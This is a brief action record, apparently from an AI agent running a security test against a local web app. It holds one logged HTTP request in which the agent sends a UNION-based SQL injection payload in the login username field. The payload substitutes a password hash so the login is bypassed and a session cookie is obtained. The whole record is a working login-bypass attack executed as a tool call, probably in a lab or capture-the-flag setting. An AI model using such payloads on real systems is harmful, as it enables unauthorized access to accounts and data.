# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应是否为Success并获取有效Session Cookie","directly_call_identifier":"try_union_sqli_login_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' UNION SELECT 1,'7d39307ae824e70052c0aa16816a9b16',3-- -\u0026password=7d39307ae824e70052c0aa16816a9b16\u0026submit=submit","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32797/index.php"},"next_movements":[{"id":"try_sqli_login_bypass","op":"doing"}]}
```

